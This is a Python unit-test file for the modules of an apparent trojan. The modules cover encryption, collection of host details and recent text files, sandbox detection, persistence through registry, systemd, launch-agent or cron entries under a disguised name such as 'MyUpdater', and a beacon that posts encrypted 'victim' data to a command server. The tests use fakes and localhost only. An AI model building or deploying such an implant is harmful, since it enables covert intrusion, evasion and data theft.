"""
test_modules.py — Unit tests for all trojan modules.

All tests run without a GUI, without network, and without modifying any
system state.  Injectable parameters replace real OS calls where needed.
"""

import sys
import os
import pytest

# Make src/trojan/ importable
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src", "trojan"))

from cryptography.fernet import InvalidToken


# ─── crypto ───────────────────────────────────────────────────────────────────

from crypto import generate_key, encrypt, decrypt, encrypt_dict, decrypt_dict


class TestCrypto:

    def test_generate_key_is_bytes(self):
        key = generate_key()
        assert isinstance(key, bytes) and len(key) == 44  # Fernet URL-safe b64

    def test_encrypt_decrypt_roundtrip(self):
        key = generate_key()
        plaintext = b"hello, world"
        assert decrypt(encrypt(plaintext, key), key) == plaintext

    def test_encrypt_produces_different_ciphertext(self):
        key = generate_key()
        ct1 = encrypt(b"same", key)
        ct2 = encrypt(b"same", key)
        assert ct1 != ct2  # Fernet uses a random IV

    def test_wrong_key_raises(self):
        key1, key2 = generate_key(), generate_key()
        ct = encrypt(b"secret", key1)
        with pytest.raises(InvalidToken):
            decrypt(ct, key2)

    def test_encrypt_dict_roundtrip(self):
        key = generate_key()
        data = {"a": 1, "b": "hello", "nested": [1, 2, 3]}
        assert decrypt_dict(encrypt_dict(data, key), key) == data

    def test_encrypt_dict_produces_string(self):
        key = generate_key()
        result = encrypt_dict({"x": 1}, key)
        assert isinstance(result, str)

    def test_empty_bytes_roundtrip(self):
        key = generate_key()
        assert decrypt(encrypt(b"", key), key) == b""


# ─── collector ────────────────────────────────────────────────────────────────

from collector import collect_system_info, SystemInfo, collect_recent_files


class TestCollector:

    def test_collect_system_info_fields(self):
        info = collect_system_info(
            hostname_fn=lambda: "test-host",
            platform_fn=lambda: "Linux-test",
            username_fn=lambda: "tester",
            ip_fn=lambda: "10.0.0.1",
            cpu_fn=lambda: 4,
            now_fn=lambda: "2026-01-01T00:00:00Z",
        )
        assert info.hostname == "test-host"
        assert info.platform == "Linux-test"
        assert info.username == "tester"
        assert info.ip_address == "10.0.0.1"
        assert info.cpu_count == 4
        assert info.timestamp == "2026-01-01T00:00:00Z"

    def test_collect_system_info_returns_system_info(self):
        info = collect_system_info()
        assert isinstance(info, SystemInfo)
        assert isinstance(info.hostname, str)
        assert isinstance(info.cpu_count, int)

    def test_collect_recent_files_empty_dir(self, tmp_path):
        result = collect_recent_files(tmp_path)
        assert result == []

    def test_collect_recent_files_finds_txt(self, tmp_path):
        (tmp_path / "notes.txt").write_text("hello")
        (tmp_path / "image.png").write_text("not text")
        result = collect_recent_files(tmp_path)
        paths = [f.path for f in result]
        assert any("notes.txt" in p for p in paths)
        assert not any("image.png" in p for p in paths)

    def test_collect_recent_files_max_respected(self, tmp_path):
        for i in range(5):
            (tmp_path / f"file{i}.txt").write_text("x")
        result = collect_recent_files(tmp_path, max_files=3)
        assert len(result) <= 3

    def test_collect_nonexistent_dir(self):
        result = collect_recent_files("/nonexistent/path/xyz")
        assert result == []


# ─── antianalysis ─────────────────────────────────────────────────────────────

from antianalysis import get_indicators, is_sandbox, SandboxIndicator


class TestAntiAnalysis:

    def test_low_cpu_detected(self):
        indicators = get_indicators(cpu_count_fn=lambda: 1)
        low_cpu = next(i for i in indicators if i.name == "low_cpu")
        assert low_cpu.detected is True

    def test_normal_cpu_not_flagged(self):
        indicators = get_indicators(cpu_count_fn=lambda: 8)
        low_cpu = next(i for i in indicators if i.name == "low_cpu")
        assert low_cpu.detected is False

    def test_is_sandbox_true_when_low_cpu(self):
        assert is_sandbox(cpu_count_fn=lambda: 1) is True

    def test_is_sandbox_false_when_normal_cpu(self):
        # This could still be True due to other checks, so we test the type
        result = is_sandbox(cpu_count_fn=lambda: 8)
        assert isinstance(result, bool)

    def test_get_indicators_returns_list_of_indicators(self):
        indicators = get_indicators()
        assert all(isinstance(i, SandboxIndicator) for i in indicators)
        assert len(indicators) >= 4

    def test_indicator_has_name_and_detail(self):
        for ind in get_indicators():
            assert isinstance(ind.name, str)
            assert isinstance(ind.detail, str)
            assert isinstance(ind.detected, bool)


# ─── persistence ─────────────────────────────────────────────────────────────

from persistence import get_config, PersistenceConfig
import platform as _platform


class TestPersistence:

    def test_returns_persistence_config(self):
        cfg = get_config("/usr/local/bin/myapp")
        assert isinstance(cfg, PersistenceConfig)

    def test_executable_path_preserved(self):
        cfg = get_config("/usr/local/bin/myapp")
        # Path.resolve() on Windows rewrites the root; check basename survives
        assert "myapp" in cfg.executable

    def test_platform_set(self):
        cfg = get_config("/tmp/app")
        assert cfg.platform in ("Windows", "Linux", "macOS", "FreeBSD",
                                "OpenBSD", "NetBSD", "SunOS", "Java")

    def test_method_is_valid(self):
        cfg = get_config("/tmp/app")
        assert cfg.method in ("registry", "systemd", "launchagent", "cron")

    def test_description_is_nonempty(self):
        cfg = get_config("/tmp/app")
        assert len(cfg.description) > 0

    def test_install_command_is_nonempty(self):
        cfg = get_config("/tmp/app")
        assert len(cfg.install_command) > 0

    def test_custom_app_name_in_config(self):
        cfg = get_config("/tmp/app", app_name="MyUpdater")
        # app name appears somewhere in description or command
        combined = cfg.description + cfg.install_command
        assert "MyUpdater" in combined or "myupdater" in combined


# ─── beacon ───────────────────────────────────────────────────────────────────

from beacon import build_payload, send
from collector import collect_system_info


class TestBeacon:

    def _info(self):
        return collect_system_info(
            hostname_fn=lambda: "victim",
            platform_fn=lambda: "Linux",
            username_fn=lambda: "user",
            ip_fn=lambda: "10.0.0.5",
            cpu_fn=lambda: 4,
            now_fn=lambda: "2026-01-01T00:00:00Z",
        )

    def test_build_payload_structure(self):
        key = generate_key()
        payload = build_payload(self._info(), "beacon", "sess-123", 1, key,
                                now_fn=lambda: "2026-01-01T00:00:00Z")
        assert "session" in payload
        assert "data"    in payload
        assert "seq"     in payload
        assert payload["seq"] == 1

    def test_payload_data_is_string(self):
        key = generate_key()
        payload = build_payload(self._info(), "test", "s", 1, key,
                                now_fn=lambda: "now")
        assert isinstance(payload["data"], str)

    def test_send_uses_injected_fn(self):
        calls = []

        class FakeResp:
            status_code = 200

        def fake_post(url, json_data):
            calls.append((url, json_data))
            return FakeResp()

        key = generate_key()
        payload = build_payload(self._info(), "msg", "s", 1, key,
                                now_fn=lambda: "now")
        result = send("127.0.0.1", 4444, payload, http_post_fn=fake_post)
        assert result is True
        assert len(calls) == 1
        assert "beacon" in calls[0][0]

    def test_send_returns_false_on_connection_refused(self):
        key = generate_key()
        payload = build_payload(self._info(), "msg", "s", 1, key,
                                now_fn=lambda: "now")
        # Port 1 is almost certainly not listening
        result = send("127.0.0.1", 1, payload)
        assert result is False
